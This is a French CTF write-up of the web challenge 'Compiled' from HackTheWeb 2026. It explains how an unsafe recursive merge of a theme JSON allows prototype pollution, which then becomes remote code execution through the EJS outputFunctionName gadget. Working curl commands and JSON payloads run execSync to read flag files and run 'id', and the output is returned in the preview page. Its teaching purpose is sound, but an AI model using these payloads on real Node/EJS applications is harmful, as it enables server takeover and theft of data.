---
title: "Compiled — prototype pollution vers RCE (gadget EJS)"
category: "Web"
difficulty: "Medium"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 500
tags:
  - prototype-pollution
  - ejs
  - rce
  - nodejs
  - webverselabs
summary: "Un merge récursif non sécurisé d'un JSON de thème pollue Object.prototype ; le gadget EJS outputFunctionName transforme la pollution en exécution de code et exfiltre le flag dans le preview."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> Compiled est un constructeur de page link-in-bio. Un theme customizer sauvegarde couleurs, fond et style de boutons puis recharge un live preview. **Regardez de près comment le customizer sauvegarde ces réglages.**

## Recon

- Stack **Node / Express** (`x-powered-by: Express`, cookie signé `compiled_sid`).
- Builder sur `/edit`, rendu live sur `/preview`.
- `js/editor.js` : le thème est envoyé en **JSON** à `POST /api/theme` (objets imbriqués, ex. `button:{radius}`).
- Indice dans l'UI : « Theme changes are saved as a **config object** and **merged** into your page. » → **merge récursif** d'un objet contrôlé par l'utilisateur en Node = **Prototype Pollution**.

## Exploitation

### 1. Prototype pollution globale

Le merge du thème ne filtre pas les clés spéciales. On injecte via `__proto__` :

```bash
curl -b jar -X POST "$U/api/theme" -H 'Content-Type: application/json' \
  --data '{"__proto__":{"polluted":"PWNED123"}}'
```

Preuve que c'est `Object.prototype` (global), pas juste l'objet thème : une **session fraîche** `POST /api/theme {}` et un **autre endpoint** `POST /api/profile {}` renvoient aussi `"polluted":"PWNED123"`. Tout objet du process hérite désormais de nos propriétés.

### 2. De la pollution au RCE (gadget EJS)

`/preview` est rendu **server-side** (artefacts de whitespace typiques d'**EJS**). EJS lit ses options de compilation sur un objet qui, faute de clé propre, **remonte sur `Object.prototype`**. Le gadget connu : **`outputFunctionName`**, qu'EJS insère littéralement dans la fonction compilée (`var <outputFunctionName> = __append;`).

Confirmation time-based :

```json
{"__proto__":{"outputFunctionName":"x;global.process.mainModule.require('child_process').execSync('sleep 6');x"}}
```

`GET /preview` prend **~7 s** = RCE confirmée.

### 3. Exfiltration

Le code injecté s'exécute **dans le corps de la fonction EJS**, où `__append` (le buffer de sortie) est accessible. On écrit la sortie commande directement dans le HTML du preview :

```json
{"__proto__":{"outputFunctionName":"x = __append; __append(global.process.mainModule.require('child_process').execSync('cat /flag* 2>/dev/null; echo ---; id').toString()); var y"}}
```

```bash
U="https://<instance>.webverselabs-pro.com"
# 1) polluer outputFunctionName (JSON ci-dessus via --data @payload.json)
curl -sk -b jar -X POST "$U/api/theme" -H 'Content-Type: application/json' --data @payload.json
# 2) déclencher le rendu : la sortie apparaît dans la page
curl -sk -b jar "$U/preview" | grep -oE 'WEBVERSE\{[^}]+\}'
```

Résultat dans le preview :

```
WEBVERSE{REDACTED}
---
uid=1100(compiled) gid=1100(compiled) groups=1100(compiled)
```

## Récapitulatif

**Chaîne :** `POST /api/theme {"__proto__":{...}}` pollue `Object.prototype` (merge récursif) → gadget EJS `outputFunctionName` → RCE → `__append(execSync('cat /flag*'))` recrache le flag dans `/preview`.
